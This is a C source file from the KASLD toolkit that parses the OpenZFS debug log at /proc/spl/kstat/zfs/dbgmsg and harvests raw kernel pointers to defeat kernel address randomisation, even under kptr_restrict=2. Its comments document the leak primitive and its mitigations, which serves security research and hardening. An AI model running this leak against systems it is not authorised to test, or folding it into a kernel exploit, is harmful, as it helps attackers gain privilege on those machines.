// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Recover kernel virtual addresses from the OpenZFS debug message log at
// /proc/spl/kstat/zfs/dbgmsg.
//
// OpenZFS (an out-of-tree filesystem, common on NAS / storage / root-on-ZFS
// systems) writes operational debug messages to a procfs ring buffer. Since
// commit a887d653b ("Restrict kstats and print real pointers", v0.8.0, 2019)
// the formatter prints REAL pointers with %px, and every message line is
// prefixed with the current task's address (commit 5caeef02f, 2023):
//
//   <timestamp>  <curthread> <file>:<line>:<func>(): <message>
//
//   %px curthread  -> the running task_struct kernel virtual address
//                     (slab-allocated -> direct-map region)
//   message bodies additionally print other %px pointers (e.g. RAID-Z
//   reconstruct rm=%px), occasionally including code/module pointers.
//
// The log is also full of sizes, offsets, object ids and device paths, and on
// several architectures any of those can look like a kernel address. A pointer
// is told from them by how the kernel prints it: zero-padded to the full width
// of a pointer, and as a field of its own. Such a value is then classified
// against the kernel virtual address windows, and dropped if it is in none.
//
// Because the disclosure uses %px (raw), it is NOT affected by
// kernel.kptr_restrict, which sanitises only %pK. The pointer is printed
// in full at ANY kptr_restrict level, so this survives the hardened profile
// (kptr_restrict=2) where %pK-based and kallsyms paths are masked.
// The only gate is the file's permission.
//
// Leak primitive:
//   Data leaked:      kernel virtual addresses (task_struct curthread; occas.
//                     text/module/vmalloc pointers from message bodies)
//   Kernel subsystem: OpenZFS SPL debug log (module/os/linux/zfs/zfs_debug.c)
//   Data structure:   zfs_dbgmsgs procfs_list ring buffer
//   Address type:     virtual (direct-map; sometimes text / module / vmalloc)
//   Method:           parsed (procfs read)
//   Status:           unfixed by design (debug log prints real pointers)
//   Access check:     procfs file permission only — NOT kptr_restrict
//
// Default exposure:
//   /proc/spl/kstat/zfs/dbgmsg is mode 0600 (root-only) since v0.8.0; the
//   raw-%px and 0600-restriction were introduced together, by design. This
//   component fires when that gate is relaxed in practice:
//   - ancient ZFS (< 0.8.0 / pre-2019) where the kstat default was 0644;
//   - admin chmod / ACL / tmpfiles rule loosening it for a monitoring or
//     support-collection service account (ZFS docs point users at dbgmsg);
//   - a debugging session left world-readable.
//
// Mitigations:
//   Keep /proc/spl/kstat/zfs/dbgmsg mode 0600 (the default). Unloading the
//   zfs module removes the source. No runtime sysctl affects %px.
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <ctype.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

KASLD_EXPLAIN(
    "Parses kernel virtual addresses from the OpenZFS debug log at "
    "/proc/spl/kstat/zfs/dbgmsg. Each message line is prefixed with the "
    "running task_struct address, printed with %px (a raw, unhashed "
    "pointer), and message bodies print further %px pointers. Because the "
    "disclosure is %px rather than %pK, it is unaffected by "
    "kernel.kptr_restrict and survives even kptr_restrict=2. The log is "
    "mode 0600 by default (since ZFS 0.8.0); this fires on ancient ZFS that "
    "defaulted to 0644, or where an admin relaxed the permission for "
    "monitoring/diagnostics.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:files\n"
           "note:bypasses_kptr_restrict\n");

#define DBGMSG_PATH "/proc/spl/kstat/zfs/dbgmsg"
#define SEEN_MAX 256

/* Already-emitted values, so a curthread repeated on every line is reported
 * once. */
static unsigned long g_seen[SEEN_MAX];
static int g_nseen;

static int already_seen(unsigned long v) {
  for (int i = 0; i < g_nseen; i++)
    if (g_seen[i] == v)
      return 1;
  if (g_nseen < SEEN_MAX)
    g_seen[g_nseen++] = v;
  return 0;
}

/* Classify a kernel-VAS address into a region and emit it.
 *
 * The log prints whatever pointer a message carried — the running task_struct,
 * a SPA, a function — so nothing but the value itself says which region it
 * belongs to. Asking the window predicates in order would resolve every
 * ambiguous address in favour of text, because the text window contains the
 * linear map on most architectures and kasld_addr_is_directmap() is written as
 * "below the text window", which is empty exactly where the two collide: a
 * direct-map task_struct on ppc32/ppc64/s390 came back tagged kernel_text.
 * kasld_addr_classify() reports that ambiguity instead of resolving it. */
static int emit_addr(unsigned long addr) {
  enum kasld_region region = kasld_addr_classify(addr);
  if (region == REGION_UNKNOWN)
    return 0; /* not a kernel virtual address — drop */

  kasld_found("dbgmsg leaked kernel pointer: 0x%lx (%s)", addr,
              kasld_region_wire(region));
  kasld_result_sample(KASLD_TYPE_VIRT, region, addr, NULL, CONF_PARSED);
  return 1;
}

/* True if the `len` hex digits at `run`, on `line`, are how the kernel prints a
 * pointer.
 *
 * %p and %px pad to the full width of a pointer, so a run of any other length
 * is something else. The numbers beside them are printed at their natural
 * length, and may have that many digits by chance: eight, on a 32-bit kernel,
 * is an ordinary size in bytes. A decimal number has neither a letter nor a
 * leading zero, so a run with neither is refused.
 *
 * A pointer is also a field of its own. A run inside a device path, a UUID or a
 * 0x-prefixed number is not. */
static int is_pointer(const char *line, const char *run, size_t len) {
  if (len != 2 * sizeof(void *))
    return 0;
  if (run == line || !strchr(" =(", run[-1]))
    return 0;
  if (!strchr(" ,):\n", run[len])) /* the end of the string is found too */
    return 0;
  return run[0] == '0' || strspn(run, "0123456789") < len;
}

/* Scan one log line for pointers, and emit those inside a kernel window. */
static int scan_line(const char *line) {
  const char *p = line;
  int emitted = 0;
  while (*p) {
    if (!isxdigit((unsigned char)*p)) {
      p++;
      continue;
    }
    const char *run = p;
    while (isxdigit((unsigned char)*p))
      p++;
    unsigned long v;
    if (is_pointer(line, run, (size_t)(p - run)) &&
        kasld_addr_parse(run, 16, &v, NULL) && v && !already_seen(v))
      emitted += emit_addr(v);
  }
  return emitted;
}

int main(int argc, char **argv) {
  kasld_cli(argc, argv);

  kasld_info("scanning %s for kernel pointers ...", DBGMSG_PATH);
  FILE *f = kasld_fopen(DBGMSG_PATH, "r");
  if (!f) {
    if (errno == EACCES || errno == EPERM) {
      kasld_err("%s not readable (mode 0600 - the default since ZFS 0.8.0)",
                DBGMSG_PATH);
      return KASLD_EXIT_NOPERM;
    }
    return KASLD_EXIT_UNAVAILABLE; /* ZFS not loaded / no debug log */
  }

  kasld_info("scanning %s for kernel pointers (raw %%px - not kptr_restricted)",
             DBGMSG_PATH);

  char *line = NULL;
  size_t size = 0;
  int total = 0;
  while (getline(&line, &size, f) != -1)
    total += scan_line(line);
  free(line);
  fclose(f);

  if (!total)
    kasld_info("no kernel-VAS pointers found in %s (log empty or no entries)",
               DBGMSG_PATH);
  return 0;
}
